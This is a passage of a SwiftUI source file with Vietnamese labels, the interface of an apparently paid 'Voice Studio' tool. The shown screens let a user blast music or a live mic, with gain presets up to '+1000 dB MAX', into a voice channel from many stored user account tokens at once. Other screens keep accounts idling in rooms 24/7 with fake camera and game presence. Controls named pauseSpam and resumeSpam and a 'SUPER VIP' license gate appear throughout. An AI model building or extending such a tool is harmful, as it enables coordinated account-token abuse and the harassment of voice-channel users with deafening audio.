                            FeatureLockedOverlayView(
                                featureTitle: "Xả Nhạc & Live Mic 1000dB",
                                icon: "music.mic",
                                color: .purple
                            )
                        } else {
                            if !license.isFeatureUnlocked(.music) || !license.isFeatureUnlocked(.liveMic) {
                                HStack(spacing: 8) {
                                    Image(systemName: "lock.fill").foregroundColor(.orange)
                                    Text(!license.isFeatureUnlocked(.music)
                                         ? "Key hiện chỉ mở khóa Live Mic (chưa mở Xả Nhạc)."
                                         : "Key hiện chỉ mở khóa Xả Nhạc (chưa mở Live Mic).")
                                        .font(.caption.bold())
                                        .foregroundColor(.orange)
                                    Spacer()
                                }
                                .padding(10)
                                .background(Color.orange.opacity(0.12), in: RoundedRectangle(cornerRadius: 12, style: .continuous))
                            }
                            VoiceNowPlayingCard()
                            VoiceTokenAndChannelCard(activeSheet: $activeSheet)
                            VoicePlaylistQueueCard(activeSheet: $activeSheet)
                            VoiceCombatEffectsCard()
                            ParallelFakeGameDeckCard(isForMusic: true)
                            VoiceMusicMainActionCard()
                            if !musicStream.logs.isEmpty {
                                VoiceTerminalLogCard(
                                    title: "Nhật Ký Xả Nhạc",
                                    accent: .red,
                                    logs: musicStream.logs,
                                    onClear: { musicStream.logs.removeAll() }
                                )
                            }
                        }
                    } else {
                        if !license.isFeatureUnlocked(.voice) {
                            FeatureLockedOverlayView(
                                featureTitle: "Treo Phòng Voice 24/7",
                                icon: "waveform.circle.fill",
                                color: .indigo
                            )
                        } else {
                            VoiceTreoHeroCard()
                            VoiceTreoChannelCard(activeSheet: $activeSheet)
                            VoiceTreoConfigCard()
                            VoiceTreoGoLiveCard(activeSheet: $activeSheet)
                            VoiceTreoFakeCamCard(activeSheet: $activeSheet)
                            Group {
                                ParallelLiveMicDeckCard()
                                ParallelFakeGameDeckCard(isForMusic: false)
                            }
                            VoiceTreoActionCard()
                            Group {
                                if !voiceRoom.sessions.isEmpty {
                                    VoiceTreoSessionsCard()
                                }
                                if !voiceRoom.logs.isEmpty {
                                    VoiceTerminalLogCard(
                                        title: "Nhật Ký Kết Nối",
                                        accent: .indigo,
                                        logs: voiceRoom.logs,
                                        onClear: { voiceRoom.logs.removeAll() }
                                    )
                                }
                            }
                        }
                    }
                }
                .padding(.horizontal, 16)
                .padding(.top, 4)
                .padding(.bottom, 96)
            }
            .scrollDismissesKeyboard(.interactively)
        }
        .frame(maxWidth: .infinity, maxHeight: .infinity, alignment: .top)
        .background {
            ZStack(alignment: .top) {
                Color(UIColor.systemGroupedBackground)
                    .ignoresSafeArea()
                LinearGradient(
                    colors: [accentStart.opacity(0.14), accentEnd.opacity(0.04), Color.clear],
                    startPoint: .top,
                    endPoint: .bottom
                )
                .frame(height: 240)
                .ignoresSafeArea(edges: .top)
                .animation(.easeInOut(duration: 0.35), value: mode)
            }
        }
        .onAppear {
            DispatchQueue.main.async {
                syncAllowedVoiceModes()
            }
        }
        .onChange(of: license.allowedFeatures) { _ in
            DispatchQueue.main.async {
                syncAllowedVoiceModes()
            }
        }
        .sheet(item: $activeSheet) { sheet in
            switch sheet {
            case .guildPicker:
                VoiceGuildPickerSheet(isForSpam: mode == .xaMic)
            case .musicDocument:
                DocumentPicker(contentTypes: [.audio, .movie, .video, .mpeg4Movie, .quickTimeMovie], allowsMultipleSelection: true) { _ in } onPickMultiple: { urls in
                    musicStream.addFiles(urls: urls)
                }
            case .musicPhoto:
                PhotoLibraryPicker(filterMode: .videosOnly) { url, _ in
                    musicStream.addFiles(urls: [url])
                }
            case .streamMedia:
                DocumentPicker(contentTypes: [.movie, .video, .mpeg4Movie, .quickTimeMovie, .image, .audio], allowsMultipleSelection: false) { url in
                    voiceRoom.pickMediaFile(url: url, forStream: true)
                }
            case .camMedia:
                DocumentPicker(contentTypes: [.movie, .video, .mpeg4Movie, .quickTimeMovie, .image, .audio], allowsMultipleSelection: false) { url in
                    voiceRoom.pickMediaFile(url: url, forStream: false)
                }
            case .streamPhoto:
                PhotoLibraryPicker(filterMode: .imagesAndVideos) { url, _ in
                    voiceRoom.pickMediaFile(url: url, forStream: true)
                }
            case .camPhoto:
                PhotoLibraryPicker(filterMode: .imagesAndVideos) { url, _ in
                    voiceRoom.pickMediaFile(url: url, forStream: false)
                }
            }
        }
    }

    private var studioTopBar: some View {
        HStack(spacing: 12) {
            ZStack {
                RoundedRectangle(cornerRadius: 12, style: .continuous)
                    .fill(accentGradient)
                    .frame(width: 40, height: 40)
                    .shadow(color: accentStart.opacity(0.35), radius: 8, y: 4)
                Image(systemName: mode == .xaMic ? "flame.fill" : "waveform")
                    .font(.system(size: 18, weight: .bold))
                    .foregroundColor(.white)
            }

            VStack(alignment: .leading, spacing: 2) {
                Text(mode == .xaMic ? "Voice Studio • Xả Nhạc" : "Voice Studio • Treo Room")
                    .font(.system(size: 18, weight: .bold, design: .rounded))
                    .foregroundStyle(.primary)
                    .lineLimit(1)
                    .minimumScaleFactor(0.85)

                HStack(spacing: 6) {
                    if isAnyBackgroundEngineActive {
                        HStack(spacing: 4) {
                            VoiceLivePulseDot(color: .green, ringSize: 12, dotSize: 6, duration: 1.0)
                            Text("24/7 CHẠY NỀN")
                                .font(.system(size: 10, weight: .heavy, design: .rounded))
                                .foregroundColor(.green)
                        }
                        .padding(.horizontal, 7)
                        .padding(.vertical, 2)
                        .background(Color.green.opacity(0.14))
                        .clipShape(Capsule())
                    } else {
                        Text("WebRTC • DAVE E2EE • 0% GPU Nền")
                            .font(.system(size: 11, weight: .medium))
                            .foregroundStyle(.secondary)
                            .lineLimit(1)
                    }
                }
            }

            Spacer(minLength: 6)

            CompactDismissKeyboardButton()

            Text(mode == .xaMic ? "SUPER VIP" : "24/7 PRO")
                .font(.system(size: 10, weight: .black, design: .rounded))
                .tracking(0.5)
                .foregroundColor(.white)
                .padding(.horizontal, 10)
                .padding(.vertical, 5)
                .background(accentGradient)
                .clipShape(Capsule())
                .shadow(color: accentStart.opacity(0.25), radius: 6, y: 2)
        }
        .padding(.horizontal, 16)
        .padding(.top, 10)
        .padding(.bottom, 6)
    }

    private var floatingModeSwitcher: some View {
        HStack(spacing: 6) {
            modePillButton(
                target: .xaMic,
                title: "Xả Nhạc VIP",
                icon: "flame.fill",
                isLive: musicStream.isPlaying,
                liveColor: musicStream.isPaused ? .orange : .green,
                colors: [Color(red: 0.95, green: 0.24, blue: 0.28), Color(red: 1.0, green: 0.50, blue: 0.14)]
            )
            modePillButton(
                target: .treoRoom,
                title: "Treo Room 24/7",
                icon: "waveform.circle.fill",
                isLive: voiceRoom.isRunning,
                liveColor: .green,
                colors: [Color(red: 0.36, green: 0.34, blue: 0.96), Color(red: 0.62, green: 0.28, blue: 0.95)]
            )
        }
        .padding(4)
        .background(Color(UIColor.secondarySystemGroupedBackground))
        .clipShape(Capsule())
        .overlay(
            Capsule().stroke(Color.primary.opacity(0.08), lineWidth: 1)
        )
        .shadow(color: Color.black.opacity(0.06), radius: 8, y: 3)
    }

    private func syncAllowedVoiceModes() {
        let canXa = license.isFeatureUnlocked(.music) || license.isFeatureUnlocked(.liveMic)
        let canTreo = license.isFeatureUnlocked(.voice)
        if mode == .xaMic && !canXa && canTreo {
            mode = .treoRoom
        } else if mode == .treoRoom && !canTreo && canXa {
            mode = .xaMic
        }
        let canMusic = license.isFeatureUnlocked(.music)
        let canMic = license.isFeatureUnlocked(.liveMic)
        if musicStream.sourceMode == .musicOnly && !canMusic && canMic {
            musicStream.sourceMode = .liveMicOnly
        } else if musicStream.sourceMode == .liveMicOnly && !canMic && canMusic {
            musicStream.sourceMode = .musicOnly
        } else if musicStream.sourceMode == .musicAndMic && (!canMusic || !canMic) {
            if canMusic { musicStream.sourceMode = .musicOnly }
            else if canMic { musicStream.sourceMode = .liveMicOnly }
        }
    }

    private func modePillButton(
        target: TabMode,
        title: String,
        icon: String,
        isLive: Bool,
        liveColor: Color,
        colors: [Color]
    ) -> some View {
        let selected = (mode == target)
        let locked = (target == .xaMic && !license.isFeatureUnlocked(.music) && !license.isFeatureUnlocked(.liveMic))
            || (target == .treoRoom && !license.isFeatureUnlocked(.voice))
        let shadowBase = colors.first ?? .red
        return Button {
            guard !locked else { return }
            withAnimation(.spring(response: 0.32, dampingFraction: 0.78)) {
                mode = target
            }
        } label: {
            HStack(spacing: 6) {
                Image(systemName: locked ? "lock.fill" : icon)
                    .font(.system(size: 13, weight: .bold))
                    .foregroundColor(locked ? .orange : (selected ? .white : .secondary))
                Text(title)
                    .font(.system(size: 13, weight: .bold, design: .rounded))
                    .lineLimit(1)
                    .minimumScaleFactor(0.85)
                if isLive && !locked {
                    Circle()
                        .fill(selected ? Color.white : liveColor)
                        .frame(width: 7, height: 7)
                }
            }
            .foregroundColor(locked ? .secondary.opacity(0.45) : (selected ? .white : .secondary))
            .frame(maxWidth: .infinity)
            .padding(.vertical, 10)
            .background(
                Group {
                    if selected && !locked {
                        LinearGradient(colors: colors, startPoint: .leading, endPoint: .trailing)
                    } else {
                        Color.clear
                    }
                }
            )
            .clipShape(Capsule())
            .shadow(color: (selected && !locked) ? shadowBase.opacity(0.32) : .clear, radius: 6, y: 3)
            .opacity(locked ? 0.55 : 1.0)
        }
        .buttonStyle(.plain)
        .disabled(locked)
        .allowsHitTesting(!locked)
    }
}

// ==============================================================================
// MARK: - MODULAR CARDS FOR TAB 1: XẢ NHẠC VIP & LIVE MIC
// ==============================================================================

private struct VoiceNowPlayingCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager
    @ObservedObject private var license = LicenseManager.shared
    @State private var isDraggingTimeline = false
    @State private var dragTimelineSeconds: Double = 0

    private func isSourceModeLocked(_ sm: AudioSourceMode) -> Bool {
        switch sm {
        case .musicOnly: return !license.isFeatureUnlocked(.music)
        case .liveMicOnly: return !license.isFeatureUnlocked(.liveMic)
        case .musicAndMic: return !license.isFeatureUnlocked(.music) || !license.isFeatureUnlocked(.liveMic)
        }
    }

    var body: some View {
        let isLive = musicStream.isPlaying
        let readyCount = musicStream.activeSessions.filter { $0.isVoiceUDPReady }.count

        VoiceStudioUI.card(
            borderColor: isLive ? Color.red.opacity(0.35) : Color.primary.opacity(0.07),
            borderWidth: isLive ? 1.5 : 1
        ) {
            sourceModeStrip
            liveStatusRow(isLive: isLive, readyCount: readyCount)
            trackVisualHeader(isLive: isLive)
            if musicStream.sourceMode.usesMicrophone {
                liveMicQuickControl(isLive: isLive)
            }
            if musicStream.sourceMode != .liveMicOnly {
                timelineSeekBlock
            }
            transportControlsRow(isLive: isLive)
        }
    }

    private var sourceModeStrip: some View {
        HStack(spacing: 6) {
            ForEach(AudioSourceMode.allCases) { sm in
                let sel = (musicStream.sourceMode == sm)
                let smLocked = isSourceModeLocked(sm)
                Button {
                    guard !smLocked else { return }
                    withAnimation(.easeInOut(duration: 0.2)) {
                        musicStream.sourceMode = sm
                    }
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: smLocked ? "lock.fill" : sm.icon)
                            .font(.system(size: 11, weight: .bold))
                            .foregroundColor(smLocked ? .orange : (sel ? .white : .primary))
                        Text(sm.rawValue)
                            .font(.system(size: 12, weight: .bold, design: .rounded))
                            .lineLimit(1)
                    }
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 9)
                    .background(
                        Group {
                            if sel && !smLocked {
                                LinearGradient(colors: [.red, .orange], startPoint: .leading, endPoint: .trailing)
                            } else {
                                Color(UIColor.tertiarySystemGroupedBackground)
                            }
                        }
                    )
                    .foregroundColor(smLocked ? .secondary.opacity(0.45) : (sel ? .white : .primary))
                    .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                    .opacity(smLocked ? 0.55 : 1.0)
                }
                .buttonStyle(.plain)
                .disabled(smLocked)
                .allowsHitTesting(!smLocked)
            }
        }
    }

    private func liveStatusRow(isLive: Bool, readyCount: Int) -> some View {
        HStack(spacing: 8) {
            if isLive && !musicStream.isPaused {
                VoiceLivePulseDot(color: .red, ringSize: 18, dotSize: 9, duration: 0.9)
            } else {
                Circle()
                    .fill(isLive ? Color.orange : Color.secondary.opacity(0.5))
                    .frame(width: 9, height: 9)
            }

            Text(musicStream.statusText)
                .font(.system(size: 13, weight: .bold, design: .rounded))
                .foregroundStyle(isLive ? (musicStream.isPaused ? .orange : .red) : .secondary)
                .lineLimit(1)

            Spacer()

            if isLive {
                VoiceStudioUI.microBadge("⚡ \(readyCount) TOKEN", bg: Color.red.opacity(0.16), fg: .red)
            } else {
                VoiceStudioUI.microBadge("SẴN SÀNG", bg: Color(UIColor.tertiarySystemGroupedBackground), fg: .secondary)
            }
        }
    }

    private func trackVisualHeader(isLive: Bool) -> some View {
        HStack(spacing: 14) {
            ZStack {
                RoundedRectangle(cornerRadius: 14, style: .continuous)
                    .fill(
                        LinearGradient(
                            colors: isLive
                                ? [Color(red: 0.95, green: 0.22, blue: 0.28), Color(red: 1.0, green: 0.50, blue: 0.14)]
                                : [Color.red.opacity(0.18), Color.orange.opacity(0.12)],
                            startPoint: .topLeading,
                            endPoint: .bottomTrailing
                        )
                    )
                    .frame(width: 54, height: 54)

                if isLive && !musicStream.isPaused {
                    HStack(alignment: .bottom, spacing: 3) {
                        ForEach(0..<4, id: \.self) { i in
                            let rawLvl = i < musicStream.visualizerLevels.count ? musicStream.visualizerLevels[i] : 0.4
                            let safeLvl = rawLvl.isFinite ? min(1.0, max(0.0, rawLvl)) : 0.4
                            Capsule()
                                .fill(Color.white)
                                .frame(width: 4, height: max(8, safeLvl * 28))
                        }
                    }
                    .frame(height: 30)
                } else {
                    Image(systemName: musicStream.sourceMode == .liveMicOnly ? "mic.fill" : "music.note")
                        .font(.system(size: 22, weight: .bold))
                        .foregroundColor(isLive ? .white : .red)
                }
            }

            VStack(alignment: .leading, spacing: 4) {
                Text(musicStream.sourceMode == .liveMicOnly ? "🎙️ Nói Qua Mic Trực Tiếp" : musicStream.currentSongTitle)
                    .font(.system(size: 16, weight: .bold, design: .rounded))
                    .foregroundColor(.primary)
                    .lineLimit(1)

                ScrollView(.horizontal, showsIndicators: false) {
                    HStack(spacing: 5) {
                        VoiceStudioUI.microBadge(musicStream.voicePreset.rawValue, bg: Color.purple.opacity(0.15), fg: .purple)
                        VoiceStudioUI.microBadge(musicStream.earMode.rawValue, bg: Color.indigo.opacity(0.15), fg: .indigo)
                        VoiceStudioUI.microBadge(musicStream.audioFX.rawValue, bg: Color.red.opacity(0.12), fg: .red)
                        if musicStream.isMaxMode {
                            VoiceStudioUI.microBadge("V9 MAX", bg: Color.orange.opacity(0.18), fg: .orange)
                        }
                    }
                }
            }

            Spacer(minLength: 0)
        }
    }

    private func liveMicQuickControl(isLive: Bool) -> some View {
        let micActuallyOpen = isLive && !musicStream.isPaused && !musicStream.isMicMuted
        let safeOutDb = musicStream.outputDbFS.isFinite ? musicStream.outputDbFS : -60.0
        return VStack(alignment: .leading, spacing: 8) {
            HStack(spacing: 8) {
                Image(systemName: micActuallyOpen ? "mic.and.signal.meter.fill" : "mic.slash.fill")
                    .font(.system(size: 13, weight: .bold))
                    .foregroundColor(micActuallyOpen ? .green : .secondary)
                Text(micActuallyOpen
                     ? "Mic đang thu • Pre-Amp: \(AudioDecibels.formatGainDb(musicStream.micGainDb)) (\(String(format: "%.1f dBFS", safeOutDb)))"
                     : (isLive ? "Mic đang tạm tắt" : "Mic đang TẮT • Cài sẵn: \(AudioDecibels.formatGainDbWithPercent(musicStream.micGainDb))"))
                    .font(.system(size: 12, weight: .bold, design: .rounded))
                    .foregroundColor(micActuallyOpen ? .primary : .secondary)
                    .lineLimit(1)
                Spacer()
                if isLive {
                    Button {
                        musicStream.isMicMuted.toggle()
                    } label: {
                        Text(musicStream.isMicMuted ? "Mở Mic" : "Tắt Tiếng Mic")
                            .font(.system(size: 11, weight: .bold))
                            .foregroundColor(musicStream.isMicMuted ? .green : .orange)
                            .padding(.horizontal, 10)
                            .padding(.vertical, 5)
                            .background((musicStream.isMicMuted ? Color.green : Color.orange).opacity(0.16), in: Capsule())
                    }
                    .buttonStyle(.plain)
                } else {
                    VoiceStudioUI.microBadge("ĐÃ TẮT MIC", bg: Color.secondary.opacity(0.14), fg: .secondary)
                }
            }

            GeometryReader { geo in
                let safeW = geo.size.width.isFinite ? max(0, geo.size.width) : 0
                let safeLvl = musicStream.micInputLevel.isFinite ? min(1.0, max(0.0, CGFloat(musicStream.micInputLevel))) : 0
                ZStack(alignment: .leading) {
                    Capsule().fill(Color.primary.opacity(0.08))
                    Capsule()
                        .fill(LinearGradient(colors: [.green, .orange, .red], startPoint: .leading, endPoint: .trailing))
                        .frame(width: min(safeW, max(min(6, safeW), safeW * safeLvl)))
                }
            }
            .frame(height: 8)

            StudioSmoothSlider(value: $musicStream.micGainDb, range: -6.0...1000.0, step: 1.0, tint: .green)

            HStack(spacing: 6) {
                ForEach([Float(0), Float(50), Float(200), Float(500), Float(1000)], id: \.self) { g in
                    VoiceStudioUI.presetChip(
                        label: g == 0 ? "0 dB" : (g == 1000 ? "+1000 dB MAX" : "+\(Int(g)) dB"),
                        isSelected: abs(musicStream.micGainDb - g) < 1.5,
                        color: .green
                    ) { musicStream.micGainDb = g }
                }
            }

            if musicStream.sourceMode == .musicAndMic {
                Toggle(isOn: $musicStream.autoDuckMusic) {
                    Text("Tự giảm nhỏ nhạc nền khi bạn nói (Auto-Duck MC)")
                        .font(.system(size: 11, weight: .semibold))
                        .foregroundStyle(.secondary)
                }
                .tint(.green)
            }
        }
        .padding(11)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 13, style: .continuous))
    }

    private var timelineSeekBlock: some View {
        let totalDur = (musicStream.duration.isFinite && musicStream.duration > 0.1) ? musicStream.duration : 0.1
        let safeCur = musicStream.currentTime.isFinite ? max(0, musicStream.currentTime) : 0
        let shownTime = isDraggingTimeline ? min(max(0, dragTimelineSeconds), totalDur) : min(safeCur, totalDur)
        let remainTime = max(0, totalDur - shownTime)

        return VStack(spacing: 6) {
            if musicStream.duration.isFinite && musicStream.duration > 0.1 {
                StudioNativeUISlider(
                    value: min(totalDur, max(0, shownTime)),
                    minValue: 0,
                    maxValue: totalDur,
                    step: 0,
                    tint: .red,
                    onValueChanged: { newVal in
                        guard newVal.isFinite else { return }
                        let clamped = min(totalDur, max(0, newVal))
                        dragTimelineSeconds = clamped
                        if !isDraggingTimeline {
                            musicStream.seek(to: clamped)
                        }
                    },
                    onEditingChanged: { editing in
                        if editing {
                            dragTimelineSeconds = min(totalDur, max(0, safeCur))
                            isDraggingTimeline = true
                            musicStream.isUserScrubbing = true
                        } else {
                            let target = min(totalDur, max(0, dragTimelineSeconds))
                            isDraggingTimeline = false
                            musicStream.isUserScrubbing = false
                            musicStream.seek(to: target)
                        }
                    }
                )
                .frame(height: 32)

                HStack(spacing: 8) {
                    Text(VoiceStudioUI.formatSeconds(shownTime))
                        .font(.system(size: 12, weight: .bold, design: .monospaced))
                        .foregroundColor(isDraggingTimeline ? .red : .primary)

                    Button {
                        musicStream.skip(by: -10)
                    } label: {
                        Label("10s", systemImage: "gobackward.10")
                            .font(.system(size: 11, weight: .bold, design: .rounded))
                            .padding(.horizontal, 8)
                            .padding(.vertical, 4)
                            .background(Color.red.opacity(0.12), in: Capsule())
                            .foregroundColor(.red)
                    }
                    .buttonStyle(.plain)

                    Button {
                        musicStream.skip(by: 10)
                    } label: {
                        Label("10s", systemImage: "goforward.10")
                            .font(.system(size: 11, weight: .bold, design: .rounded))
                            .padding(.horizontal, 8)
                            .padding(.vertical, 4)
                            .background(Color.red.opacity(0.12), in: Capsule())
                            .foregroundColor(.red)
                    }
                    .buttonStyle(.plain)

                    Spacer()

                    Text("-\(VoiceStudioUI.formatSeconds(remainTime)) / \(VoiceStudioUI.formatSeconds(musicStream.duration))")
                        .font(.system(size: 11, weight: .semibold, design: .monospaced))
                        .foregroundStyle(.secondary)
                }
            } else {
                HStack {
                    Image(systemName: "clock")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                    Text("Chọn bài nhạc bên dưới để hiện thanh thời gian & tua nhạc")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                    Spacer()
                }
            }
        }
        .padding(.horizontal, 10)
        .padding(.vertical, 8)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
    }

    private func transportControlsRow(isLive: Bool) -> some View {
        HStack(spacing: 10) {
            Button {
                musicStream.playPrevious()
            } label: {
                Image(systemName: "backward.fill")
                    .font(.system(size: 14, weight: .bold))
                    .foregroundColor(.primary)
                    .frame(width: 38, height: 38)
                    .background(Color(UIColor.tertiarySystemGroupedBackground))
                    .clipShape(Circle())
            }
            .disabled(musicStream.playlist.isEmpty)
            .opacity(musicStream.playlist.isEmpty ? 0.45 : 1)

            if isLive {
                Button {
                    if musicStream.isPaused {
                        musicStream.resumeSpam()
                    } else {
                        musicStream.pauseSpam()
                    }
                } label: {
                    HStack(spacing: 6) {
                        Image(systemName: musicStream.isPaused ? "speaker.wave.3.fill" : "speaker.slash.fill")
                        Text(musicStream.isPaused ? "Phát Tiếp" : "Tạm Ngắt")
                    }
                    .font(.system(size: 13, weight: .bold, design: .rounded))
                    .padding(.horizontal, 14)
                    .frame(height: 38)
                    .background(musicStream.isPaused ? Color.green.opacity(0.18) : Color.orange.opacity(0.18))
                    .foregroundColor(musicStream.isPaused ? .green : .orange)
                    .clipShape(Capsule())
                }
            }

            Button {
                musicStream.playNext()
            } label: {
                Image(systemName: "forward.fill")
                    .font(.system(size: 14, weight: .bold))
                    .foregroundColor(.primary)
                    .frame(width: 38, height: 38)
                    .background(Color(UIColor.tertiarySystemGroupedBackground))
                    .clipShape(Circle())
            }
            .disabled(musicStream.playlist.isEmpty)
            .opacity(musicStream.playlist.isEmpty ? 0.45 : 1)

            Spacer()

            Button {
                switch musicStream.loopMode {
                case .loopAll: musicStream.loopMode = .loopOne
                case .loopOne: musicStream.loopMode = .shuffle
                case .shuffle: musicStream.loopMode = .loopAll
                }
            } label: {
                HStack(spacing: 5) {
                    Image(systemName: musicStream.loopMode.icon)
                        .font(.system(size: 12, weight: .bold))
                    Text(musicStream.loopMode.rawValue)
                        .font(.system(size: 11, weight: .bold, design: .rounded))
                        .lineLimit(1)
                }
                .padding(.horizontal, 11)
                .frame(height: 34)
                .background(Color.red.opacity(0.14))
                .foregroundColor(.red)
                .clipShape(Capsule())
            }
        }
    }
}

private struct VoiceTokenAndChannelCard: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var musicStream: MusicStreamManager
    @Binding var activeSheet: VoiceRoomActiveSheet?

    var body: some View {
        let activeCount = VoiceStudioUI.activeTokens(in: app).count
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "person.3.fill", colors: [Color.red, Color.orange])
                VStack(alignment: .leading, spacing: 1) {
                    Text("Trận Pháp & Kênh Xả")
                        .font(.system(size: 16, weight: .bold, design: .rounded))
                    Text(musicStream.multiTokenMode ? "Chạy đồng loạt \(activeCount) token" : "Chạy đơn 1 token chỉ định")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                }
                Spacer()
            }

            HStack(spacing: 8) {
                VoiceStudioUI.tactileOptionPill(
                    title: "Cả Dàn (\(activeCount))",
                    icon: "person.3.fill",
                    isSelected: musicStream.multiTokenMode,
                    accent: .red
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) { musicStream.multiTokenMode = true }
                }

                VoiceStudioUI.tactileOptionPill(
                    title: "1 Token",
                    icon: "person.fill",
                    isSelected: !musicStream.multiTokenMode,
                    accent: .red
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) { musicStream.multiTokenMode = false }
                }
            }

            if !musicStream.multiTokenMode {
                HStack(spacing: 10) {
                    Text("Token xuất thủ")
                        .font(.subheadline.weight(.semibold))
                        .foregroundStyle(.secondary)
                    Spacer()
                    Menu {
                        ForEach(app.tokens) { t in
                            Button {
                                musicStream.selectedToken = t
                            } label: {
                                HStack {
                                    Text(t.username)
                                    if (musicStream.selectedToken?.id ?? app.activeToken?.id) == t.id {
                                        Image(systemName: "checkmark")
                                    }
                                }
                            }
                        }
                    } label: {
                        HStack(spacing: 6) {
                            let currentTok = musicStream.selectedToken ?? app.activeToken ?? app.tokens.first
                            if let t = currentTok {
                                if let url = t.avatarURL {
                                    AsyncImage(url: url) { img in img.resizable().scaledToFill() }
                                    placeholder: { Circle().fill(.gray.opacity(0.4)) }
                                    .frame(width: 22, height: 22)
                                    .clipShape(Circle())
                                }
                                Text(t.username)
                                    .font(.subheadline.bold())
                                    .foregroundColor(.primary)
                                    .lineLimit(1)
                            } else {
                                Text("Chưa có token")
                                    .font(.subheadline)
                                    .foregroundStyle(.secondary)
                            }
                            Image(systemName: "chevron.up.chevron.down")
                                .font(.caption2.bold())
                                .foregroundStyle(.secondary)
                        }
                        .padding(.horizontal, 12)
                        .padding(.vertical, 8)
                        .background(Color(UIColor.tertiarySystemGroupedBackground))
                        .clipShape(Capsule())
                    }
                }
            }

            VStack(alignment: .leading, spacing: 8) {
                HStack(spacing: 8) {
                    HStack(spacing: 6) {
                        Image(systemName: "number")
                            .font(.caption.bold())
                            .foregroundStyle(.secondary)
                        TextField("Dán ID phòng Voice...", text: $musicStream.targetChannelId)
                            .textFieldStyle(.plain)
                            .font(.system(size: 14, design: .monospaced))
                            .keyboardType(.numberPad)
                            .onChange(of: musicStream.targetChannelId) { newVal in
                                let trimmed = newVal.trimmingCharacters(in: .whitespacesAndNewlines)
                                if let selCh = musicStream.selectedChannel, selCh.id != trimmed {
                                    musicStream.selectedChannel = nil
                                    musicStream.selectedGuild = nil
                                }
                            }
                        if !musicStream.targetChannelId.isEmpty {
                            Button {
                                musicStream.targetChannelId = ""
                            } label: {
                                Image(systemName: "xmark.circle.fill")
                                    .font(.caption)
                                    .foregroundStyle(.secondary)
                            }
                        }
                    }
                    .padding(.horizontal, 12)
                    .padding(.vertical, 10)
                    .background(Color(UIColor.tertiarySystemGroupedBackground))
                    .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))

                    Button {
                        activeSheet = .guildPicker
                    } label: {
                        HStack(spacing: 5) {
                            Image(systemName: "speaker.wave.2.fill")
                            Text("Chọn Kênh")
                        }
                        .font(.system(size: 13, weight: .bold, design: .rounded))
                        .foregroundColor(.white)
                        .padding(.horizontal, 14)
                        .padding(.vertical, 11)
                        .background(LinearGradient(colors: [.red, .orange], startPoint: .leading, endPoint: .trailing))
                        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
                    }
                }

                if let g = musicStream.selectedGuild, let c = musicStream.selectedChannel {
                    HStack(spacing: 6) {
                        Image(systemName: "checkmark.circle.fill")
                            .foregroundColor(.green)
                            .font(.caption)
                        Text("\(g.name)  ›  \(c.displayName)")
                            .font(.caption.bold())
                            .foregroundColor(.green)
                            .lineLimit(1)
                        Spacer()
                    }
                    .padding(.horizontal, 10)
                    .padding(.vertical, 7)
                    .background(Color.green.opacity(0.12))
                    .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                }
            }
        }
    }
}

private struct VoicePlaylistQueueCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager
    @Binding var activeSheet: VoiceRoomActiveSheet?

    var body: some View {
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "music.note.list", colors: [Color.pink, Color.red])
                VStack(alignment: .leading, spacing: 1) {
                    Text("Danh Sách Nhạc")
                        .font(.system(size: 16, weight: .bold, design: .rounded))
                    Text("\(musicStream.playlist.count) bài trong hàng đợi")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                }
                Spacer()

                Button {
                    activeSheet = .musicDocument
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "folder.badge.plus")
                        Text("Nạp File")
                    }
                    .font(.caption.bold())
                    .foregroundColor(.white)
                    .padding(.horizontal, 12)
                    .padding(.vertical, 7)
                    .background(LinearGradient(colors: [.red, .orange], startPoint: .leading, endPoint: .trailing))
                    .clipShape(Capsule())
                }
            }

            HStack(spacing: 8) {
                Button {
                    activeSheet = .musicPhoto
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "photo.on.rectangle.angled").font(.caption2)
                        Text("Lấy Từ Video Ảnh").font(.caption.bold())
                    }
                    .padding(.horizontal, 11)
                    .padding(.vertical, 6)
                    .background(Color.purple.opacity(0.14))
                    .foregroundColor(.purple)
                    .clipShape(Capsule())
                }

                Button {
                    musicStream.addAllPresets()
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "star.fill").font(.caption2)
                        Text("Nạp Mẫu VIP").font(.caption.bold())
                    }
                    .padding(.horizontal, 11)
                    .padding(.vertical, 6)
                    .background(Color.orange.opacity(0.14))
                    .foregroundColor(.orange)
                    .clipShape(Capsule())
                }

                if !musicStream.playlist.isEmpty {
                    Button {
                        musicStream.clearPlaylist()
                    } label: {
                        HStack(spacing: 5) {
                            Image(systemName: "trash").font(.caption2)
                            Text("Xóa Hết").font(.caption.bold())
                        }
                        .padding(.horizontal, 11)
                        .padding(.vertical, 6)
                        .background(Color.red.opacity(0.12))
                        .foregroundColor(.red)
                        .clipShape(Capsule())
                    }
                }
                Spacer()
            }

            if musicStream.playlist.isEmpty {
                VStack(spacing: 8) {
                    Image(systemName: "music.note")
                        .font(.system(size: 28, weight: .semibold))
                        .foregroundStyle(.red.opacity(0.75))
                    Text("Hàng đợi nhạc đang trống")
                        .font(.subheadline.bold())
                    Text("Bấm \"Nạp File\" để chọn nhiều file .mp3, .m4a, .wav cùng lúc.")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                        .multilineTextAlignment(.center)
                }
                .frame(maxWidth: .infinity)
                .padding(.vertical, 20)
                .padding(.horizontal, 12)
